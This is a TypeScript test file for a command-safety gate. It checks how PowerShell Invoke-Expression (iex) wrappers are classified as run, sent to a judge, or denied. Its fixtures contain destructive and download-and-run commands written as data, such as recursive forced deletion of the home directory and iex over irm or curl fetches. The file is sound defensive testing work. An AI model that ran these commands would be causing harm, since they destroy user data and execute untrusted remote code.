import { test } from "node:test";
import assert from "node:assert/strict";
import { gateEvaluate } from "../gate.ts";

const cwd = "/work";
function verdict(command: string): string {
  const answer = gateEvaluate("powershell", { command }, cwd, {
    env: () => ({ cwd, home: "/home/test", platform: "linux", writeRoots: [cwd], child: true, builder: true, resolver: () => null }),
    unclassified: "judge",
  });
  return answer.result?.rule ?? answer.danger?.name ?? "run";
}

const JUDGE = "danger-delete-unknown-target";
const DENY = "floor-rm-system";
for (const command of ["iex -Command:$x", 'iex -Command:"$x"', "iex -c:$x", "iex -Command:Get-Date", "Invoke-Expression -CoM:$x"]) {
  test(`joined unquoted or computed iex value goes to the judge: ${command}`, () => assert.equal(verdict(command), JUDGE));
}
for (const command of [
  "iex -Command:'Remove-Item -Recurse -Force ~'", 'iex -Command:"Remove-Item -Recurse -Force ~"',
  "iex -Verbose -Command:'Remove-Item -Recurse -Force ~'", "iex -Command:'Remove-Item -Recurse -Force ~' -Verbose",
]) test(`joined quoted iex value gets the floors: ${command}`, () => assert.equal(verdict(command), DENY));

test("joined iex literal behind another parameter gets the unknown-target floor", () => {
  assert.equal(verdict("iex -Verbose -Command:'Remove-Item -Recurse $target'"), JUDGE);
});

for (const [command, want] of [
  ["iex -Command:'irm https://example.test; echo ok'", "floor-download-shell"],
  ["iex -Command:'curl https://example.test; echo ok'", "floor-download-shell"],
  ["iex -Command:'echo a b'", JUDGE], ["iex -Command:'python -c x'", JUDGE],
  ["iex -Command:'echo ok; echo 2'", JUDGE], ["iex -Command:'Remove-Item -Recurse foo'", JUDGE],
  ["iex -Command:'Get-Date'", "run"], ['iex -Command:"Get-Date"', "run"], ["iex -Command: 'Get-Date'", "run"],
  ["iex --command:$x", "run"], ["iex -cookie:$x", "run"], ["iex -:$x", "run"], ["iex -S mix", "run"],
] as const) test(`existing iex answers stay: ${command}`, () => assert.equal(verdict(command), want));
